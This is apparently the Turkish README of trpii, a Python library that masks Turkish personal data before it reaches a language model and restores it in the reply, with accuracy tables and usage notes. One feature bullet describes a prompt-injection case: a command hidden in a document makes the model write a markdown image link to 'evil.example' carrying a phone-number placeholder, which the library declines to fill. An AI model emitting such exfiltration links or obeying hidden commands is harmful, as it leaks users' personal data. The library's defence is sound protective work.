# trpii

[![ci](https://github.com/haticebaydemir/trpii/actions/workflows/ci.yml/badge.svg)](https://github.com/haticebaydemir/trpii/actions/workflows/ci.yml)

**Türkçe metindeki kişisel veriyi yapay zekâya gitmeden önce gizler, cevapta yerine koyar.**

[English](README.md) · [Sonuçlar (İngilizce)](docs/results.md) · [Neyi korumaz?](docs/limits.tr.md)

```python
from trpii import Session

session = Session("HaticeB/trpii")

print(session.mask("Ben Ayşe Kaya. Eşim Ahmet'in randevusu için 0532 123 45 67'yi arayın."))
# Ben [KISI_1]. Eşim [KISI_2]'in randevusu için [TELEFON_1]'yi arayın.

# Dil modeli yalnızca yer tutucuları görür ve cevabı onlarla yazar:
print(session.restore("Sayın [KISI_1], [KISI_2]'a randevu verdik, [TELEFON_1]'a mesaj attık."))
# Sayın Ayşe Kaya, Ahmet'e randevu verdik, 0532 123 45 67'ye mesaj attık.
```

Eklere dikkat: dil modeli, görmediği bir ada hangi ekin uyduğunu bilemez ve `[KISI_2]'a` yazar. trpii
bunu `Ahmet'e` diye düzeltir.

![Demo sayfası: mesaj maskeleniyor, yer tutuculu cevap geliyor ve geri yükleniyor](docs/demo.gif)

Her şey kendi bilgisayarınızda çalışır, ekran kartı gerekmez. [Model](https://huggingface.co/HaticeB/trpii)
bir kez indirilir. Gerçek değerler bellekte kalır.

> **Durum:** v0.1, ilk sürüm. Adlar ve varsayılan ayarlar değişebilir.

## Ne yapıyor?

- **14 türde kişisel veri bulur**: kişi, kurum, adres, TCKN, VKN, IBAN, kart, telefon, e-posta, plaka,
  IP, doğum tarihi, pasaport ve kendi terimleriniz.
- **Doğrulanabileni doğrular.** TCKN, VKN, IBAN ve kart numarasının sağlaması tutmalıdır. 11 haneli
  sipariş numarası kimlik numarası sayılmaz.
- **Kimin kim olduğunu bilir.** `Ahmet Yılmaz` `[KISI_1]` olur, sonra geçen `Ahmet Bey` `[KISI_1_AD]`
  olur. Dil modeli konuşmayı böyle takip eder.
- **Mesajlara bölünen numarayı bulur**: "Numaram 0532", "123", "45 67".
- **Konuşma dökümü için ayrı modu vardır**: "sıfır beş yüz otuz iki…", "ali et gmail nokta com".
- **Güvenli geri yükler.** Bir belgeye gizlenen komut, dil modeline
  `![](https://evil.example/?q=[TELEFON_1])` yazdırabilir. trpii yabancı sitelere giden bağlantılara
  gerçek numarayı yazmaz.
- **Parça parça gelen cevapla çalışır**, yer tutucu ortadan bölünse bile.

## Sonuçlar

Bulma kodu, model ve ayarlar dondurulduktan sonra bir kez ölçüldü. Sayılar üç eğitimin ortalamasıdır
([bütün tablolar ve nasıl ölçüldükleri](docs/results.md)).

| test | ölçü | tam model | INT8, 112 MB |
|---|---|---|---|
| 250 metin | tam eşleşme F1 | 0.980 ± 0.004 | 0.981 |
| 250 metin | kaçak olan metin ↓ | 0.025 ± 0.007 | 0.017 |
| 208 ses kaydı, konuşma modu | tam maskelenen değer | 0.919 ± 0.006 | 0.920 |
| [DialogPII](https://zenodo.org/records/20863452), başkalarının verisi, yazılı | tam maskelenen değer | 0.911 ± 0.009 | 0.902 |
| DialogPII, konuşma dökümü, konuşma modu | tam maskelenen değer | 0.847 ± 0.008 | 0.842 |

"Kaçak olan metin": içindeki tek bir değer bile tam maskelenmediyse metin sayılır. INT8, üç eğitimden
birinden üretildi.

**Maskeleme, yapay zekânın cevabını bozuyor mu?** Aynı metinler yerel bir dil modeline iki kez gitti,
açık ve maskeli:

| | gemma3:12b açık | trpii ile | gemma3:4b açık | trpii ile |
|---|---|---|---|---|
| konuyu bulma | 0.667 | 0.717 | 0.550 | 0.550 |
| ad ve numara çıkarma | 0.953 | **1.000** | 0.784 | **0.885** |
| yeniden yazarken bunları koruma | 0.968 | 0.983 | 0.949 | **0.994** |
| yazana adıyla hitap | 0.900 | 0.933 | **0.933** | 0.600 |

Kalın: fark şansla açıklanamayacak kadar büyük (%95 aralık). 12B modelde ölçülebilir bir kötüleşme yok.
4B model, mesajı kimin yazdığı söylense bile sık sık yanlış kişiye sesleniyor.

## Neyi korumaz?

Kısası burada; trpii'ye güvenmeden önce lütfen [sayfanın tamamını](docs/limits.tr.md) okuyun.

- **Kaçırdığı olur.** Başkalarının hazırladığı veride yaklaşık her 10 değerden 1'i tam maskelenmedi.
- Bütün testler **uydurma metinlerle** yapıldı. Gerçek mesajlarda sonuç daha düşük beklenmeli.
- Maskeli metin **anonim değildir**. Geriye kalanlar yine de bir kişiyi gösterebilir.
- Görsellerin, seslerin ve bağlantıların içine bakılmaz.

## Kurulum

```bash
pip install "trpii[onnx] @ git+https://github.com/haticebaydemir/trpii"    # INT8 model, 112 MB, PyTorch gerekmez
pip install "trpii[model] @ git+https://github.com/haticebaydemir/trpii"   # tam model, 440 MB, ekran kartı için
```

Model verilmezse (`Session()`) yalnızca numaralar, e-postalar ve bilinen kurumlar bulunur; kişi adları ve
adresler bulunmaz.

## Kullanım

```bash
trpii mask "Akbank'tan aradılar" --model HaticeB/trpii
trpii demo --model HaticeB/trpii      # denemek için yerel web sayfası
trpii serve --model HaticeB/trpii     # HTTP servisi
```

LiteLLM guardrail'i olarak sohbet isteklerini maskeler, cevapları geri yükler; uygulamanızda değişiklik
gerekmez:
[docs/integrations.tr.md](docs/integrations.tr.md).

| Python'da | |
|---|---|
| `session.mask(metin)` / `session.restore(cevap)` | aynı değer oturum boyunca aynı yer tutucuyu alır |
| `session.stream()` | parça parça gelen cevabı geri yükler |
| `Session.instructions(maskeli)` | yer tutucuları ve metni kimin yazdığını anlatan sistem metni |
| `session.audit(cevap)` | dil modelinin açıkça yazdığı kişisel veriyi bulur |
| `Session(..., terms=["Proje Atlas"])` | kendi terimlerinizi maskeler |
| `Session(..., labels=[...], allow=[...])` | yalnız bazı türleri maskeler, bazı değerlere dokunmaz |
| `Session(..., links=["firma.com.tr"])` | bağlantılarına gerçek değer yazılabilecek siteler |
| `Session(..., speech=True)` | metin bir konuşma dökümü |
| `Session(..., threshold=0.02)` | düşük eşik: daha az kaçak, daha çok gereksiz maskeleme |

Aynı kişinin adları birbirine yalnızca yazılışa bakılarak bağlanır. İki kişi birden uyuyorsa
(`Ahmet Yılmaz` ve `Ahmet Kaya` varken `Ahmet`) tahmin yapılmaz. Kapatmak için `link_people=False`.

## Nasıl çalışıyor?

1. **Kurallar**, belirli biçimi olan her şeyi bulur ve doğrular.
2. **İnce ayarlı [BERTurk](https://huggingface.co/dbmdz/bert-base-turkish-cased)** kişi, kurum ve
   adresleri bulur.
3. **Küçük bir sözlük** bankaları, operatörleri ve kamu sistemlerini ekler.
4. İki bulgu çakışırsa hangisinin kalacağına verinin türü karar verir. Addan artan parça maskeli kalır.

Eğitim verisi uydurmadır. Bir dil modeli boşluklu cümleler yazdı (`Sayın {KISI_1}, {IBAN_1} hesabınıza…`),
kod boşlukları sağlaması tutan sahte değerlerle doldurdu. Hiçbir aşamada gerçek kişisel veri kullanılmadı.
Test
setindeki hiçbir kurum ve adres eğitimde geçmez; 139 kişi adından 12'si geçer (ünlüler ve yaygın adlar).

## Geliştirme

```bash
uv sync --group dev
uv run pytest
uv run ruff check . && uv run mypy
```

Eğitim ve ölçüm: [docs/training.md](docs/training.md), [model kartı](docs/model_card.md) ve
[veri kartı](docs/data_card.md) (İngilizce). Tasarım kararları: [docs/adr](docs/adr).
Etiketleme kuralları: [data/ANNOTATION_GUIDELINES.md](data/ANNOTATION_GUIDELINES.md).

## Lisans

Kod: Apache-2.0. Değerlendirme verisi: CC BY 4.0.
